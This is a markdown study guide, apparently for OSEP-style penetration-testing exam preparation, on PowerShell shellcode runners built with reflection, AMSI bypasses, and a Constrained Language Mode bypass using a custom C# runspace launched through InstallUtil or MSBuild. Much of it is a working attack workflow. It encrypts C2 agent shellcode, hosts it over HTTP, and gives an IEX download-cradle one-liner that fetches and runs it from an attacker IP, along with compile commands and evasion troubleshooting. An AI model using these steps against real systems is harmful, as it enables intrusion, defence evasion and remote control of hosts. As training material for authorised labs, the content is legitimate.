# Session 3: PowerShell Runners + CLM Bypass — Complete Guide

## What We Built

| File | Purpose | When to Use |
|------|---------|-------------|
| `ps_runner_reflection.ps1` | LookupFunc + getDelegateType shellcode runner | **Learning/reference** — understand the core technique |
| `ps_runner_cradle.ps1` | Download cradle with AMSI bypass | **Exam primary** — pull encrypted shellcode from HTTP |
| `ps_runner_clm_bypass.cs` | C# custom runspace (FullLanguage) | **When CLM is blocking you** — mandatory per instructor |
| `prepare_delivery.py` | Converts encoder output for HTTP delivery | Exam setup — creates files the cradle downloads |

---

## Theory: Why PowerShell Reflection Matters

### The Problem with Add-Type

```powershell
# This is the OBVIOUS way to call Win32 APIs from PowerShell:
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("kernel32")]
    public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
}
"@
```

**Why it fails against Defender:**
1. `Add-Type` writes a `.cs` file to `%TEMP%`
2. Calls `csc.exe` to compile it (process creation = behavioral alert)
3. The compiled DLL contains P/Invoke signatures Defender recognizes
4. Three disk writes + compiler execution = very noisy

### The Solution: Reflection

Instead of importing APIs, we **find them already loaded in memory**:

1. **LookupFunc** — Uses `UnsafeNativeMethods.GetModuleHandle()` and `GetProcAddress()` 
   (already available in System.dll) to find any Win32 API address
2. **getDelegateType** — Creates an in-memory delegate type that describes the 
   function signature (parameters + return type)
3. **GetDelegateForFunctionPointer** — Binds the address to the delegate so we can call it

**Result:** Zero disk writes. No compiler. No P/Invoke signatures. Everything in memory.

---

## Theory: Constrained Language Mode (CLM)

### What is CLM?

When AppLocker or WDAC is configured, PowerShell enters **Constrained Language Mode**:

```powershell
# Check current mode:
$ExecutionContext.SessionState.LanguageMode
# Returns: ConstrainedLanguage  (bad)
# Returns: FullLanguage          (good)
```

### What CLM Blocks

| Blocked | Why It Matters |
|---------|---------------|
| `[System.Runtime.InteropServices.Marshal]` | Can't copy shellcode to memory |
| `Add-Type` with unsafe code | Can't compile C# with P/Invoke |
| `.GetType()`, `.GetMethod()`, `.Invoke()` | Can't use reflection at all |
| `New-Object` for most types | Can't create crypto objects |
| Dynamic assemblies | Can't create delegates (getDelegateType fails) |

**In CLM, our entire reflection-based runner is dead.**

### The Bypass

CLM is enforced by `powershell.exe` — the HOST checks AppLocker policy at startup.
But `System.Management.Automation.dll` (the PowerShell engine) doesn't enforce CLM by itself.

If we create a **custom runspace** from C#, the runspace defaults to FullLanguage mode:

```csharp
// This C# code creates a "private PowerShell" that ignores CLM
Runspace rs = RunspaceFactory.CreateRunspace();
rs.Open();
// Everything inside rs runs in FullLanguage mode!
PowerShell ps = PowerShell.Create();
ps.Runspace = rs;
ps.AddScript("Your-PowerShell-Script-Here");
ps.Invoke();
```

### Delivery Methods for the CLM Bypass

The CLM bypass is a C# program — but AppLocker might also block `.exe` files.
Three delivery options (detailed in the .cs file):

| Method | Command | When |
|--------|---------|------|
| Direct EXE | `clm_bypass.exe` | If exe allowed or whitelisted path |
| InstallUtil | `InstallUtil.exe /logfile= /LogToConsole=false /U clm_bypass.dll` | AppLocker blocks exe |
| MSBuild | `MSBuild.exe clm_bypass.csproj` | AppLocker blocks exe+dll |

---

## Full Exam Workflow: Kali → Target with CLM

### Scenario: Target has AppLocker + CLM enabled

```
┌─────────────┐     HTTP      ┌──────────────┐
│  Kali Linux  │─────────────→│  Target Host  │
│              │              │  (CLM active) │
│ HTTP Server  │←─────────────│              │
│ Adaptix C2   │   Beacon     │  clm_bypass   │
└─────────────┘              │  → runspace   │
                              │  → cradle     │
                              │  → AES decrypt│
                              │  → shellcode  │
                              └──────────────┘
```

### Step-by-Step

```bash
# ═══════════════════════════════════════════
# KALI SETUP
# ═══════════════════════════════════════════

# Terminal 1: Adaptix C2 (already running from Session 1)
# Generate agent shellcode → Save as agent.bin

# Terminal 2: Encrypt shellcode
cd ~/osep_toolkit/shellcode_runners
python3 aes_encoder.py agent.bin -p "ExamP@ss2024!" -o powershell -s

# Terminal 3: Prepare HTTP delivery files
cd ~/osep_toolkit/powershell_runners
python3 prepare_delivery.py ../shellcode_runners/agent.bin.aes

# Terminal 4: Start HTTP server (hosts everything)
cd ~/osep_toolkit/powershell_runners/delivery
# Copy the cradle script here too:
cp ../ps_runner_cradle.ps1 ./
python3 -m http.server 80

# ═══════════════════════════════════════════
# ON TARGET (if CLM is NOT active)
# ═══════════════════════════════════════════

# Simple download cradle — runs our PS1 which handles AMSI + AES + execution
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.45.175/ps_runner_cradle.ps1')"

# ═══════════════════════════════════════════
# ON TARGET (if CLM IS active — use CLM bypass)
# ═══════════════════════════════════════════

# Option A: Direct exe (if exe execution allowed)
clm_bypass.exe -u http://192.168.45.175/ps_runner_cradle.ps1

# Option B: Via InstallUtil (if exe blocked by AppLocker)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U C:\path\to\clm_bypass.dll

# Option C: Via MSBuild (another AppLocker bypass)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\path\to\clm_bypass.csproj
```

---

## Compilation Quick Reference

### CLM Bypass — Standalone EXE
```cmd
:: On Windows (or cross-compile on Kali with Mono)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
  /target:exe /platform:x64 ^
  /reference:C:\Windows\assembly\GAC_MSIL\System.Management.Automation\1.0.0.0__31bf3856ad364e35\System.Management.Automation.dll ^
  /out:clm_bypass.exe ^
  ps_runner_clm_bypass.cs
```

### CLM Bypass — InstallUtil DLL
```cmd
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
  /target:library /platform:x64 ^
  /reference:C:\Windows\assembly\GAC_MSIL\System.Management.Automation\1.0.0.0__31bf3856ad364e35\System.Management.Automation.dll ^
  /reference:System.Configuration.Install.dll ^
  /out:clm_bypass.dll ^
  clm_bypass_installutil.cs
```

### Finding System.Management.Automation.dll
```powershell
# Run on target to find the exact path:
[PSObject].Assembly.Location
# Usually: C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0__31bf3856ad364e35\System.Management.Automation.dll
```

---

## Decision Tree: Which PowerShell Runner to Use

```
Is CLM active?
├── NO → Is AMSI active?
│   ├── NO → Use ps_runner_reflection.ps1 directly
│   └── YES → Use ps_runner_cradle.ps1 (has AMSI bypass built-in)
│
└── YES → Use CLM bypass first, THEN run cradle inside it
    ├── Can run .exe? → clm_bypass.exe
    ├── Can run .dll via InstallUtil? → InstallUtil version
    └── Only MSBuild? → MSBuild .csproj version
```

---

## How to Check if CLM is Active

```powershell
# Quick check:
$ExecutionContext.SessionState.LanguageMode

# If it returns "ConstrainedLanguage" → You need the CLM bypass
# If it returns "FullLanguage" → You're fine, use cradle directly
```

---

## Troubleshooting

| Problem | Cause | Fix |
|---------|-------|-----|
| "Cannot invoke method" in PS | CLM is active | Use clm_bypass.cs |
| Decryption produces garbage | Wrong password/salt/IV | Re-run encoder, copy values exactly |
| Cradle hangs, no beacon | Shellcode arch mismatch | Ensure x64 shellcode + x64 PowerShell |
| "Access denied" on VirtualAlloc | DEP/process protection | Try different target process |
| InstallUtil "not recognized" | Wrong .NET path | Use full path: `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\` |
| MSBuild fails to compile | Missing reference | Ensure System.Management.Automation.dll path is correct |
| Download cradle timeout | HTTP server not running | `cd delivery && python3 -m http.server 80` |
| AMSI bypass fails | Defender patched method | Try a different bypass (01, 02, or 03 from amsi_bypasses/) |

---

## Current Toolkit Structure

```
osep_toolkit/
├── adaptix_c2/
│   ├── ADAPTIX_SETUP_GUIDE.md
│   ├── ADAPTIX_CHEATSHEET.md
│   ├── INTEGRATION_GUIDE.md
│   ├── profile.yaml
│   └── quick_install.sh
├── amsi_bypasses/
│   ├── 01_amsi_initfailed.ps1
│   ├── 02_amsi_context.ps1
│   ├── 03_amsi_patch.ps1
│   ├── 00_test_all_bypasses.ps1
│   ├── README.md
│   └── QUICK_REFERENCE.txt
├── shellcode_runners/
│   ├── aes_encoder.py
│   ├── xor_encoder.py
│   ├── 01_basic_runner.cs
│   ├── 02_evasion_runner.cs
│   ├── 03_process_injection.cs
│   ├── 04_process_hollowing.cs
│   ├── 05_aes_process_hollowing.cs  ← EXAM PRIMARY (C#)
│   ├── 06_aes_basic_runner.cs
│   ├── ps_aes_runner.ps1            ← Session 2 PS runner
│   ├── AES_WORKFLOW_GUIDE.md
│   └── README.md
├── powershell_runners/              ← NEW (Session 3)
│   ├── ps_runner_reflection.ps1     ← Core technique with detailed comments
│   ├── ps_runner_cradle.ps1         ← Download cradle (EXAM PRIMARY for PS)
│   ├── ps_runner_clm_bypass.cs      ← CLM bypass + InstallUtil + MSBuild versions
│   ├── prepare_delivery.py          ← HTTP delivery file preparation
│   └── SESSION3_GUIDE.md            ← This file
└── MASTER_PROMPT_FOR_NEW_CHAT.md
```
